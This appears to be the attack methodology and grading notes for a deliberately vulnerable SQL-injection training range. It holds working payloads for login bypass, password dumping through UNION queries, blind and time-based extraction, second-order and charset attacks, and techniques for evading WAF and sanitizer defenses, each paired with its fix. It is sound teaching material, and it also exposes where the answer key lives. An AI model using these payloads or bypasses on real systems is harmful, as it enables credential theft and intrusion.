# Cardinal — SQL-Injection Attack Methodology

Per-attack reference. Names (tables, columns) and secrets differ per instance, so
every attack is **discovery-first**: enumerate the instance's names (Step 0), then
exploit. Payloads use the default concatenated path; browser comment is `-- -`.
Each entry gives its **difficulty**, what it **recovers**, and its **defense**.

---

## Step 0 — Reconnaissance (do this first, every instance)

Everything below needs the current instance's names. `information_schema` is
*not* randomized, so it is your map.

**0.1 Confirm injection.** The search box (`/search?q=`) is the anchor sink:
```
test%' OR '1'='1
```
If the result set changes (you get far more rows than a literal search), the
input is being parsed as structure.

**0.2 Find the column count.** The question-search projection is **7 columns**,
so a UNION there needs 7. Confirm with either:
```
zzz' ORDER BY 7-- -        (ok)   zzz' ORDER BY 8-- -   (error -> 7 columns)
zzz' UNION SELECT 1,2,3,4,5,6,7-- -
```
Columns **2–6** render on the page (title, body, author, tags, score), so put
what you want to read there. (Other sinks have different arities — noted per
attack: tag-search = 4, `/config` = 2.)

**0.3 Enumerate the tables** for this instance:
```
zzz' UNION SELECT 1,table_name,table_name,4,5,6,7 FROM information_schema.tables WHERE table_schema=database()-- -
```
You'll see this run's names (e.g. `threads`, `people`, `auth`, `service_keys`,
`options`, …). Match them to roles by their columns in the next step.

**0.4 Enumerate the columns** of a table of interest (repeat per table):
```
zzz' UNION SELECT 1,column_name,column_name,4,5,6,7 FROM information_schema.columns WHERE table_name='<TABLE>'-- -
```
From here you know, for this instance: the users table + its username column, the
credentials table + its password column (joined by `user_id` → `id`), the
settings table + its name/value columns, the api-keys table + its key column.

> Tip: columns that are **keys** (`id`, `user_id`, `question_id`) and the
> polymorphic `*_type`/`*_id` columns keep their names across instances; only the
> *descriptive* columns (title, password, username, …) move.

---

## A. Authentication bypass — *easy* → recovers: a session (log in as someone)
**Where:** `/login`, username field (concatenated into `WHERE username='…' AND password='…'`).
**Exploit:**
```
username:  ' OR '1'='1' -- 
password:  anything
```
The `OR '1'='1'` makes the row match and `-- ` comments out the password check.
**Defense/twin:** `?impl=param` binds the credentials as values → the query shape is fixed and the bypass fails.

## B. UNION extraction (passwords) — *easy* → recovers: user passwords
**Where:** `/search?q=` (7-column projection).
**Discovery:** 0.3/0.4 → users table `U` (username col `un`), credentials table `C` (password col `pw`).
**Exploit:** join credentials back to the account and read it on the page:
```
zzz' UNION SELECT 1,u.<un>,c.<pw>,4,5,6,7 FROM <U> u JOIN <C> c ON c.user_id=u.id-- -
```
Username shows as the title, password as the body. (The admin account isn't
labelled in the UI — dump all and the strong/odd password is usually the admin's,
or the instructor designates which account is "admin".)
**Defense/twin:** `?impl=param` (value bound); the RASP structural detector (`?rasp=block`) also rejects it because the parse tree gains a UNION.

## C. Boolean-blind extraction — *hard* → recovers: a password with no visible output
**Where:** `/search?q=` when you want to prove you can extract **without** the value ever appearing on the page.
**Method:** confirm a true/false oracle, then recover the secret one character at a time with `SUBSTRING` + a comparison, watching whether results come back:
```
# true  -> normal results ; false -> none
SQL%' AND (SELECT SUBSTRING(<pw>,1,1) FROM <C> WHERE user_id=(SELECT id FROM <U> WHERE <un>=0x61646d6975))=0x61-- -
```
Walk position 1→N and byte value until each character is confirmed. (Hex-encode
the username to avoid quotes.) This is the technique whose **effort scales with
the password**, so it differs every instance — the point of the range. When the
true and false pages look *identical*, use the **time-based variant (N)**.
**Defense/twin:** parameterization; a RASP/WAF that blocks `SUBSTRING`/sub-selects.

## D. Numeric-context injection — *easy/medium* → recovers: UNION data, no quotes needed
**Where:** `/search?id=` — the id is concatenated **without quotes** (`WHERE id = <id>`), so a quote-escaping sanitizer has nothing to escape.
**Exploit:**
```
/search?id=0 UNION SELECT 1,u.<un>,c.<pw>,4,5,6,7 FROM <U> u JOIN <C> c ON c.user_id=u.id-- -
```
**Defense/twin:** cast/validate the id as an integer, or bind it; `?serversan=` quote-escaping does **not** help here (nothing to escape) — a teaching point.

## E. ORDER BY identifier injection — *medium* → recovers: boolean oracle / data
**Where:** `/search?sort=` — the value is parameterized but the **sort column is an identifier**, which can't be bound, so it's concatenated.
**Exploit (boolean via ordering, or a sub-select):**
```
/search?q=a&sort=(CASE WHEN (SELECT SUBSTRING(<pw>,1,1) FROM <C> LIMIT 1)=0x61 THEN title ELSE id END)
```
Row order flips with the condition → a blind oracle that survives "we use prepared statements".
**Defense/twin:** whitelist the sort column against a fixed allow-list (the only correct fix for identifiers).

## F. Stored-procedure dynamic SQL — *medium* → recovers: UNION data through a proc
**Where:** `/search?q=…&impl=proc`. The term is passed **bound** to a stored procedure that itself does `CONCAT + PREPARE`, so "it's a stored procedure, it's safe" is false.
**Exploit:** the same UNION as (B) — injection lands *inside* the procedure:
```
/search?impl=proc&q=zzz' UNION SELECT 1,u.<un>,c.<pw>,4,5,6,7 FROM <U> u JOIN <C> c ON c.user_id=u.id-- -
```
**Note:** this path is deliberately **not** RASP-guarded — a lesson that moving SQL into a proc doesn't move the vulnerability.
**Defense/twin:** parameterize *inside* the proc (don't build dynamic SQL from the arg).

## G. Charset-confusion (GBK) — *hard* → recovers: breaks a naive escaper
**Where:** `/search?impl=gbk&q=…`. The term is escaped on the **raw bytes** by a charset-unaware `addslashes`-style escaper, then interpreted as GBK. A `0xbf` lead byte swallows the `0x5c` backslash as the 2nd half of a multibyte char, freeing the `0x27` quote.
**Method:** supply a `0xbf 0x27` sequence (percent-encoded `%bf%27`) so the injected quote survives escaping, then continue the injection. A charset-aware binder (PyMySQL's parameter binding) never mis-splits the bytes.
**Defense/twin:** use a charset-aware driver / parameterization; set the connection charset correctly.

## H. Second-order injection — *medium/hard* → recovers: data via stored-then-reused value
**Where:** your **profile "followed tags" (status)** → viewed at **`/feed`**. Writing the status is a *parameterized* insert (safe at entry); `/feed` re-uses the stored value **concatenated** into `… WHERE tags LIKE '%<status>%' …` (unsafe at use). The sink only exists once a value is stored.
**Method:**
1. Set your profile status to a payload that breaks out of the LIKE, e.g.
   `python%' UNION SELECT 1,u.<un>,c.<pw>,4,5,6,7 FROM <U> u JOIN <C> c ON c.user_id=u.id-- -`
2. Open `/feed` — the stored payload executes.
**Note:** also not RASP-guarded (the dangerous query is built later, away from the input). 
**Defense/twin:** treat stored data as untrusted **at use**, not just at entry — parameterize the re-use.

## I. Tag search — *medium* → recovers: UNION data (4-column sink)
**Where:** `/tags?q=` — concatenated LIKE over the tag name. **This projection is 4 columns** (`id, name, description, count`), so UNION needs 4; name/description render.
**Exploit:**
```
/tags?q=zzz' UNION SELECT 1,c.<pw>,'x',9 FROM <C> c-- -
```
**Defense/twin:** bind the search term (`param`).

## J. Tag filter — numeric JOIN — *medium* → recovers: UNION data via a join
**Where:** `/tags/<name>?id=<tag_id>` — the tag id is concatenated **unquoted** into a JOIN on `question_tags` (the numeric twin of D, on a join; 7-column projection).
**Exploit:**
```
/tags/anything?id=0 UNION SELECT 1,u.<un>,c.<pw>,4,5,6,7 FROM <U> u JOIN <C> c ON c.user_id=u.id-- -
```
**Defense/twin:** integer-validate / bind the id.

## K. Settings lookup — *medium* → recovers: the flag + SMTP password (2-column sink)
**Where:** `/config?key=` — the key is concatenated into `SELECT name,value FROM <settings> WHERE name='<key>'`. **2-column sink.**
**Easy functional path:** the flag is a real setting, so a plain lookup returns it:
```
/config?key=maintenance_flag        ->  CARDINAL{…}
```
**Injection (dump every setting, incl. smtp_password):**
```
/config?key=x' UNION SELECT <name_col>,<value_col> FROM <settings>-- -
```
**Defense/twin:** bind the key; don't expose a free-form config lookup.

## L. API-keys filter — access-control bypass via injection — *medium* → recovers: everyone's API keys
**Where:** `/keys?label=` (signed in). The query is scoped to *you* (`WHERE user_id=<you> AND label LIKE '%<label>%'`), but `label` is concatenated — so an `OR` escapes the ownership scope.
**Exploit:**
```
/keys?label=' OR 1=1-- -
```
Returns **all** users' keys, not just yours — injection used to defeat access control.
**Defense/twin:** bind the filter; enforce ownership in a way injection can't widen.

## M. Staff audit log — broken access control → blind SQLi — *hard* (chained)
**Where:** `/activity` — an **internal staff** audit log (logins, IPs, votes), not in the nav.
**Step 1 — broken access control:** forced-browse to `/activity` → `403 staff only`. The check trusts a **client-controlled flag** — a `staff` cookie (planted in your browser as `staff=0`) or `?staff=1`. Flip it:
```
/activity?staff=1          (or set cookie staff=1)
```
**Step 2 — blind SQLi:** the `?user=` filter is concatenated into a sub-select
`WHERE user_id=(SELECT id FROM <U> WHERE <un>='<user>')`, so it's a blind/error-based sink:
```
/activity?staff=1&user=x' OR '1'='1
/activity?staff=1&user=x' AND (SELECT SUBSTRING(<pw>,1,1) FROM <C> LIMIT 1)=0x61-- -
```
A realistic two-stage finding: privilege bypass *then* injection.
**Defense/twin:** enforce the staff role **server-side** (not a client flag); bind the filter.

## N. Time-based (timing) blind extraction — *hard* → recovers: a secret with no output and no visible true/false difference
**Where:** `/search?q=` (or any concat sink). The time twin of C: when the page
looks identical whether your condition is true or false, make the database
**pause** on "true" and read each character from the response delay.
**Method:** wrap the per-character test in `IF(<cond>, SLEEP(t), 0)` so a true
condition sleeps `t` seconds:
```
# ~2s slower iff the 1st byte of user #1's password is 'a' (0x61)
zzz' UNION SELECT IF((SELECT SUBSTRING(<pw>,1,1) FROM <C> WHERE user_id=1)=0x61,SLEEP(2),0),2,3,4,5,6,7-- -
```
Walk position 1→N and byte value, timing each request — a delayed response
confirms the byte. (`SELECT SLEEP(t)` in a UNION fires once; the `IF(...)` form
gives the per-character oracle; target any user via `user_id=` or a hex-encoded
username.) This is the attack whose **effort scales with the secret**: the number
of timed requests differs every instance because the password differs, so it
can't be memorized — and the time-to-crack is exactly what the logs capture.
**Defense/twin:** parameterization; a RASP/WAF that rejects `SLEEP`/`BENCHMARK`.

---

## Defenses and how each is bypassed (toggles)

The same request can run against a defense via per-request toggles — the benign
twin and the attack send identical bytes, differing only in whether the input is
parsed as structure. Knowing the bypass *is* part of the methodology.

- **`?impl=param`** — parameterized: the correct fix for *values*; bypass = target an **identifier** sink instead (E ORDER BY) or a **second-order**/proc path (F, H) where binding isn't applied at the dangerous point.
- **`?rasp=detect|block`** — a structural detector comparing the final parse tree to the intended shape; bypass = the paths it doesn't guard (proc F, second-order H), or keep the structure identical (pure value tampering).
- **`?serversan=denylist|escape|allowlist`** — server-side input filtering; bypass = **numeric context** (D/J: escaping quotes is useless with no quotes), keyword-case/comment tricks against a denylist, and remember an **allowlist** is the only robust one.
- **WAF + `?decode=single|double|triple`** — the proxy WAF normalizes two layers; bypass = encode the payload **one layer deeper** than the WAF so it reforms only in the app (`decode=triple`), plus HTTP-parameter tricks (duplicate `q`, the `?split`/`teamsearch` rejoin).

---

## Grading / answer key

Every instance's planted secrets and the role→name map live in its manifest
(`/shared/schema.json`, `secrets` block) — the checker's answer key. Submissions
are graded **logs-first**: a recovered secret counts as *verified* only if your
own request trail shows you extracting it (in-band or a blind sequence against the
right table); a correct value with no supporting steps is flagged *unverified*.
Time-to-crack (first request → submission) is logged per attack.
